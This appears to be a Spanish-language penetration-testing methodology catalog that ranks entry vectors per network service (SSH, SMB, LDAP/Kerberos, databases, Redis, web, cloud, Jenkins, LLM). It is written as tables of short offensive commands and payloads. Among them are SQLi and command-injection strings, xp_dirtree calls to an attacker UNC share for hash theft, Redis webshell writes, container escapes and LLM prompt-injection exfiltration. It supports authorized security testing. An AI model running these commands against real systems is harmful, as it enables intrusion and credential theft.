# VECTORS — catálogo de vectores de entrada por servicio («entrar en cualquier lado»)

> Complemento inverso de `signals.md`: allí la señal observada dispara el patrón; aquí el
> SERVICIO DETECTADO dispara la lista COMPLETA de vectores Known, rankeados por prior
> honesto. La garantía «cualquier lado»: ningún servicio se explora solo con los
> vectores que tienen señal — todos los suyos se enumeran y se ranquean, y lo que no se
> prueba queda registrado (LIBRE/GRAVEYARD) hasta justificar por qué se descarta.
>
> Fuente de priors: **campo** = receta ✅ certificada en este repo (0.7–0.9) ·
> **corpus N** = frecuencia en HexBrain (15.316 reportes H1, `hexbrain.py classes`)
> calibrada (0.3–0.75) · **clásico** = práctica estándar sin medición propia (0.3–0.6) ·
> **backlog** = candidato de `señales-candidatas-backlog.md` sin promover (0.2–0.4).
> Prior es GATE/corroboración (README de esta biblioteca), nunca término del score v2.
>
> Columna **Técnica** = token determinista que usa `vector_matrix.py` para casar el
> estado de la arista en `engagement.db` (VERIFIED/GRAVEYARD/…). Renombrar un token
> rompe el match: es clave, no etiqueta.
>
> Máquina: `python -B resources/scripts/vector_matrix.py --obs "<fingerprint>"
> [--db engagement.db --eng E] [--json]` · Receta: `resources/recipes/KB-VECT-01.md`.

## SSH (22)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Clave privada reutilizada / authorized_keys débil | ssh-key | `ssh -i id_rsa user@host`; probar `ubuntu`/`admin`/`ec2-user` con claves estándar | entry-points.md | 0.85 | campo |
| Spray de contraseña con usuarios enumerados | ssh-password-spray | usuarios de enum (LDAP/SMTP/banner) × top-20 pass; lockout por IP medir | KB-SIGNAL-01, SC-01 | 0.7 | corpus 794 |
| Bypass de auth por versión CVE | ssh-cve | banner → versión → check libssh <0.8.4, CVEs de auth | entry-points.md | 0.5 | clásico |
| Banner/versioned → fingerprint fino | ssh-banner | `nc host 22` → software+versión → `check` en HexBrain/tool-registry | tool-registry R27 | 0.6 | clásico |
| Agent forwarding / keys del propio host | ssh-agent | `ssh -A` si el host tiene agent; claves de otros hosts como pivote | red-ops-infra.md | 0.3 | clásico |
| Port knocking / servicios tras knock | ssh-knock | secuencia de puertos antes del 22 (huella de banner muda) | entry-points.md | 0.25 | backlog |

## TELNET (23)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Credenciales default de appliance | telnet-default | router/impresora/cámara/IoT: `root`/`admin`/`ubee`/blank | entry-points.md | 0.7 | campo |
| Banner → modelo → CVE/defaults del vendor | telnet-banner | `nc host 23` → modelo → buscador de defaults | entry-points.md | 0.6 | clásico |
| Cliente IAC propio cuando telnet.exe falta | telnet-iac | `telnet_client.py --probe/login/exec` (Windows sin TelnetClient) | KB-WIN-02 | 0.75 | campo |

## FTP / TFTP (21/69)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Acceso anónimo + escritura → shell | ftp-anon-write | `ftp host` anonymous; subir shell al www-root si es mirror | entry-points.md | 0.75 | campo |
| Enumeración de usuarios por mensaje | ftp-user-enum | mensajes de errorRCPT/user distinguishables | entry-points.md | 0.5 | clásico |
| vsftpd 2.3.4 backdoor | ftp-cve | banner 2.3.4 → puerto 6200 TCP backdoor | entry-points.md | 0.4 | clásico |
| TFTP: leer configs sin auth | tftp-read | `tftp -g -r <config> host`; backups de router/switch | entry-points.md | 0.45 | clásico |

## SMTP (25)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Enumeración de usuarios VRFY/RCPT | smtp-user-enum | `VRFY user` / RCPT con error distinguishable → users | entry-points.md | 0.65 | clásico |
| Open relay → envío y pivote interno | smtp-relay | `RCPT <x@interno>` desde fuera; relays abiertos = spam interno | entry-points.md | 0.4 | clásico |
| Banner/version → CVE del MTA | smtp-banner | Postfix/Exim/Kerio banner → check HexBrain | tool-registry | 0.5 | clásico |
| Spray contra webmail/OWA del mismo host | smtp-spray | usuarios SMTP × login web (25+80/443 juntos) | SC-01 lockout | 0.55 | corpus 794 |

## SMB (445/139)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Null session / guest → enum de shares | smb-null | `smbclient -N //host/IPC$`; `smbmap -H host -u ''` | entry-points.md | 0.75 | campo |
| Signing off → NTLM relay / theft | smb-relay | `crackmapexec smb host -u '' -X ntlmv1` … relay a LDAP/HTTP | ad-network.md | 0.7 | corpus |
| Shares escribibles → payload | smb-write | `put` shell/binario en share writable; servis/exec | entry-points.md | 0.65 | campo |
| CVE de protocolo/servicio por versión | smb-cve | banner → Zerologon/NoPac/SMBGhost/PrintNightmare según build | stacks-fresh | 0.6 | corpus |
| PetitPotam / coercion de NTLM | smb-coercion | `ntlmrelayx` + PetitPotam → capture de DC | ad-network.md | 0.55 | clásico |
| smbclient BackupRequest (lectura profunda) | smb-backup | `smb_backup_read.py` (gate R33, sin sobrescritura) | KB-SMB-01 | 0.6 | campo |

## NFS (111/2049)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| no_root_squash → compile setuid remoto | nfs-no-root-squash | montar, compilar binario uid0+setuid, ejecutar remoto | entry-points.md | 0.8 | campo |
| UID mapping trick (perms por UID) | nfs-uid-trick | ficheros de UID alto → chmod local → lectura remota | entry-points.md | 0.55 | clásico |
| showmount → exports y rutas ocultas | nfs-showmount | `showmount -e host`; exports = mapa del FS | entry-points.md | 0.5 | clásico |

## SNMP (161)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Community `public` de lectura | snmp-public | `snmpwalk -v2c -c public host`; sysDescr = OS exacto | entry-points.md | 0.75 | campo |
| Community de ESCRITURA → config | snmp-write | `snmpset` sobre config OID → ruta/payload (Cisco rcache) | entry-points.md | 0.5 | clásico |
| Enumeración de vecinos/rutas (enterprises) | snmp-neighbors | MIBs enterprises: vecinos CDP, rutas, usuarios | entry-points.md | 0.55 | clásico |
| Hostnames/usuarios en tabla de procesos | snmp-enum | hrProcessor/netstat tables → users y servicios internos | entry-points.md | 0.45 | clásico |

## LDAP / KERBEROS (389/88/636)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Bind anónimo → enum de usuarios/grupos | ldap-anon | `ldapsearch -x -b DC=…`; users → spray/roast | ad-network.md | 0.75 | campo |
| AS-REP roast (cuentas sin pre-auth) | ldap-asrep | `GetNPUsers.py -no-pass -usersfile` → hash cracks | ad-network.md | 0.7 | campo |
| Kerberoast (services con SPN) | ldap-kerberoast | `GetUserSPNs.py` → hashes de service accounts | ad-network.md | 0.7 | campo |
| GPP cpassword (legado 2012–) | ldap-gpp | `cpassword` en Groups.xml → descifrado V2 | ad-network.md | 0.5 | clásico |
| Password spray con política del dominio | ldap-spray | users × top-pass mid; MeasureSoft/lockout | SC-01 | 0.6 | corpus 794 |
| LDAP enum de ACLs → ruta de-write | ldap-acl | quiénes pueden Write/DCOver → BloodHound | ad-network.md | 0.55 | clásico |

## ADCS (certificates: RPC 135 + web)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| ESC1–ESC13: templates mal configurados | adcs-esc | Certipy `find /template /id:` → ESC1 (SAN+enrollee) → DA | ad-network.md | 0.7 | corpus |
| CertAuth → DaDa (autenticación con cert) | adcs-certauth | PKINIT/tgt from cert → DA sin pass | KB-PKINIT-01 | 0.75 | campo |
| Enrollment services expuestos en web | adcs-web | `/certsrv` → templates → ESC mappings | ad-network.md | 0.5 | clásico |

## DNS / NTP (53/123)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Zone transfer AXFR | dns-axfr | `dig AXFR @ns host domain`; zona = mapa interno | entry-points.md | 0.6 | clásico |
| Brute/enum de subdominios | dns-brute | diccionario sobre el NS; + crt.sh (SC-05: frescura) | web-app.md | 0.55 | corpus |
| Rebinding/resolver interno | dns-rebind | respuestas internas que el resolver público no da | intel-web.md | 0.35 | clásico |
| NTP monlist / internal hosts | ntp-monlist | `ntpdc -c monlist` → clients internos (amplification) | entry-points.md | 0.4 | clásico |
| NTP version → CVE del daemon | ntp-cve | `ntpq -c rv` → ntpdx/monlist CVEs según versión | stacks-fresh | 0.35 | clásico |

## MSSQL (1433)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| sa sin contraseña / creds de configs | mssql-sa | `sqlcmd -S host -U sa -P ''`; `.env`/web.config | entry-points.md | 0.7 | campo |
| xp_cmdshell (sa o re-enable) | mssql-xp | `EXEC xp_cmdshell 'whoami'`; desde IMPERSONATE | entry-points.md | 0.7 | campo |
| Impersonation path (no-sa → sa) | mssql-impersonate | `IS_MEMBER`/`GRANT IMPERSONATE` → EXECUTE AS | entry-points.md | 0.6 | clásico |
| Linked servers → OPENQUERY pivot | mssql-links | `SELECT * FROM sysservers` → OPENQUERY a otra máquina | entry-points.md | 0.55 | clásico |
| xp_dirtree UNC → hash theft | mssql-unc | `EXEC xp_dirtree '\\attacker\share'` → capture NTLM | entry-points.md | 0.5 | clásico |

## MySQL / MariaDB (3306)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| root sin pass / creds en configs web | mysql-creds | `mysql -u root`; grep password en `/var/www` | entry-points.md | 0.7 | campo |
| UDF RCE con FILE + secure_file_priv="" | mysql-udf | libmysqludf → `CREATE FUNCTION sys_eval` | entry-points.md | 0.6 | clásico |
| sys/schema → hosts y creds internas | mysql-enum | `sys.hosts`, `mysql.user`, logs de repliación | entry-points.md | 0.45 | clásico |

## PostgreSQL (5432)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| postgres sin pass → COPY FROM PROGRAM | pg-copy-program | `\c` template1 → `CREATE TABLE t AS SELECT …` superuser | entry-points.md | 0.7 | campo |
| dblink → loopback a otro puerto/servicio | pg-dblink | `CREATE EXTENSION dblink` → tocar servicios locales | entry-points.md | 0.5 | clásico |
| lo_import/lo_export → FS | pg-lo | lectura/escritura de ficheros como superuser | entry-points.md | 0.5 | clásico |
| Creds de la app en `.env`/config | pg-creds | mismo patrón que mysql-creds | entry-points.md | 0.6 | campo |

## Redis / MongoDB (6379/27017)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Redis sin auth → escritura de clave | redis-noauth | `CONFIG SET dir/dbfilename` → cron/ssh-key/webshell | signals.md `linux-services#redis` | 0.75 | campo |
| Redis module load → RCE | redis-module | `MODULE LOAD redis-earch` → system.exec | signals.md | 0.55 | clásico |
| Mongo sin auth → eval/shell | mongo-noauth | `mongosh --eval 'db.adminCommand…'` | entry-points.md | 0.6 | clásico |

## ORACLE (1521)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Java stored procedures → OS command | oracle-java | `DBMS_SCHEDULER`/java load → `exec` | entry-points.md | 0.55 | clásico |
| Creds default sys/CHANGE_ON_INSTALL | oracle-default | `sqlplus user/pass@host:1521/svc` | entry-points.md | 0.5 | clásico |
| TNS sniff → svc_name y versiones | oracle-tns | listener info → service names → enum | entry-points.md | 0.4 | clásico |

## RDP / WINRM / VNC (3389/5985/5900)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| WinRM basic auth con creds enum | winrm-shell | `evil-winrm -i host -u user -p pass` → shell | entry-points.md | 0.65 | campo |
| RDP: NPS/default creds + enum | rdp-default | freeRDP/xrdp; usuario de appliance | KB-PKINIT-01 | 0.55 | campo |
| VNC sin password / pass débil | vnc-none | `vncviewer host:0`; cracking de la pass de 8 chars | entry-points.md | 0.5 | clásico |
| BlueKeep/CVEs de RDP por versión | rdp-cve | versión del build → check CVEs RDP | stacks-fresh | 0.4 | clásico |

## WEB — auth y acceso (80/443/8080/…)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Credenciales default del panel | web-default-creds | admin/admin, administrator/password; vendor defaults | web-app.md | 0.8 | corpus 794 |
| Forced browse / IDOR-BOLA de objetos | web-idor | rutas /admin,/dashboard,/api/* sin auth; objects por ID | web-app.md | 0.75 | corpus 786 |
| SQLi en login (auth bypass) | web-sqli-login | `' OR 1=1 --`; union/time-based en params | web-app.md | 0.7 | corpus 319 |
| JWT: none / key confusion / kid | web-jwt | decodificar → alg:none, HS256↔RS256, kid injection | hunt-jwt-crypto | 0.6 | corpus |
| Session fixation / invalidation débil | web-session | re-login no regenera; logout no invalida | hunt-session | 0.5 | clásico |
| MFA bypass / step-up ausente | web-mfa | endpoints sensibles sin challenge; OTP reutilizable | hunt-mfa-bypass | 0.5 | clásico |
| Reset/change-email sin re-auth | web-account | change-email con solo cookie; reset token reutilizable | hunt-ato | 0.55 | clásico |

## WEB — inyección y ejecución

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Command injection en params/features | web-cmd-injection | `` `;id\|$(id)` `` en ping/nslookup/filters | web-app.md | 0.65 | corpus 234 |
| SSTI (Jinja/Twig/Freemarker/Velocity) | web-ssti | `{{7*7}}` → engine fingerprint → RCE | offensive-ssti | 0.6 | corpus 347 |
| Deserialización nativa (pickle/ysoserial) | web-deser | Java/PHP/Python objects → gadget → RCE | offensive-deserialization | 0.55 | corpus |
| XXE en uploads XML/DOCX/SVG | web-xxe | entity externo → SSRF/file read; blind OOB | offensive-xxe | 0.5 | clásico |
| XPath/LDAP/NoSQL injection en queries | web-query-inj | `$regex`, `*` como user; operador inyectado | hunt-nosqli | 0.5 | corpus |
| File upload: doble extensión/magic/null | web-upload | shell.php.jpg; PNG header en PHP; ZIP slip | hunt-file-upload | 0.65 | corpus |
| LFI/path traversal → logs/proc/session | web-lfi | `../../../etc/passwd`; /var/log; php://filter | web-app.md | 0.6 | corpus 245 |
| SSRF → metadata interno | web-ssrf | 169.254.169.254; rebinding; gopher→Redis | hunt-ssrf | 0.65 | corpus 295 |

## WEB — lógica, estado y superficie

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Business logic: races, negativos, stacking | web-logic | cupones race; cantidad negativa; decimal overflow | hunt-business-logic | 0.65 | corpus 395 |
| XSS reflected/stored/DOM según sink | web-xss | contexto + ejecución observada (no «200 OK») | hunt-xss | 0.7 | corpus 2480 |
| Open redirect → OAuth/SSRF chain | web-open-redirect | params de URL; chain con login/SSRF | offensive-open-redirect | 0.45 | corpus 344 |
| CSRF sin token / SameSite débil | web-csrf | state-change GET; SameSite absent | web-app.md | 0.45 | corpus 514 |
| CORS reflect-any / null origin | web-cors | Origin reflejado + credentials; null | hunt-cors | 0.4 | clásico |
| Cache poisoning / deception | web-cache | X-Forwarded-Host; Fat GET; Armor bypass | hunt-cache-poison | 0.5 | corpus |
| HTTP smuggling / desync | web-smuggle | CL.TE/TE.CL; banco loopback certificado | KB-SMUGGLE-01 | 0.6 | campo |
| Header injection / CRLF en responses | web-crlf | params reflejados en headers; split response | bypass-matrix F8 | 0.4 | clásico |
| Information disclosure: .env/.git/backups | web-disclosure | `/.env`, `/.git/config`, backups, robots, error pages | web-app.md | 0.7 | corpus 1454 |
| API surface: GraphQL introspection/REST | web-api | `/graphql` introspection; endpoints no documentados | hunt-graphql | 0.55 | corpus |
| SPA bundle mining (rutas/endpoints cliente) | web-spa | harvest chunks → manifest → lazy-imports | KB-SPAH-01 | 0.6 | campo |
| WAF bypass por familia F1–F9 | web-waf-bypass | encoding/case/comment/chunking según vendor | bypass-matrix | 0.55 | campo |

## DOCKER / K8S / CLOUD (2375/6443/10250/IMDS)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| docker.sock rw → escape al host | k8s-docker-sock | montar /host y chroot; grupo docker = root | cloud-containers.md | 0.75 | campo |
| K8s API anónimo / kubelet readonly | k8s-anon | `curl :10250/pods`; :6443/api sin auth | cloud-containers.md | 0.55 | clásico |
| IMDS → creds/role de la instancia | cloud-imds | 169.254.169.254 metadata; SSRF→IMDS chain | cloud-containers.md | 0.7 | corpus |
| S3/Blob/GCS buckets públicos o writable | cloud-buckets | listing anónimo; ACLs de escritura | cloud-containers.md | 0.5 | clásico |
| IAM privesc: PassRole/assume chains | cloud-iam | rutas de rol → account/region pivot | cloud-containers.md | 0.5 | clásico |

## JENKINS / TOMCAT / JAVA APPS (8080/8005/8009/1099)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| Jenkins script console (Groovy) | jenkins-groovy | `/script` → `println "id".execute()`; creds.xml | entry-points.md | 0.7 | campo |
| Tomcat Manager deploy WAR | tomcat-war | `mvn package` WAR → manager upload → shell | entry-points.md | 0.65 | campo |
| AJP GhostCat (8009) | tomcat-ajp | `..;/` traversal → WEB-INF → WAR con creds | bypass-matrix | 0.5 | clásico |
| RMI/JDWP expuestos | java-rmi-jdwp | `rmi-dumpregistry`; JDWP → RCE por debug | entry-points.md | 0.5 | clásico |
| Actuator/health/env en Spring | spring-actuator | `/actuator/env` → props y creds; heapdump | web-app.md | 0.6 | corpus |

## MÓVIL / FIRMWARE / LLM / GUI (superficies que no son puertos)

| Vector | Técnica | Núcleo/comando | Respaldo | Prior | Origen |
|---|---|---|---|---|---|
| APK/IPA: strings + resources + deeplinks | mobile-apk | jadx/apktool → endpoints, keys, deep links | mobile-hardware.md | 0.65 | campo |
| Firmware: binwalk → FS → creds/keys | firmware-extract | `binwalk -e`; extraer FS → secrets y services | firmware-binary.md | 0.7 | campo |
| UART/serial expuesto en board IoT | firmware-uart | pins TX/RX → console → login | firmware-binary.md | 0.5 | clásico |
| LLM: prompt injection directo/indirecto | llm-injection | system vs user vs tool-output; exfil vía canal | llm-ai-security.md | 0.7 | campo |
| LLM: tools/MCP/RAG poisoning | llm-tools | tool schema abuse; documentos en RAG = datos | llm-ai-security.md | 0.6 | campo |
| GUI/Native: snapshot-first + assertions | gui-snapshot | Playwright accessibility snapshot → oráculo | gui-web-lane.md | 0.6 | campo |
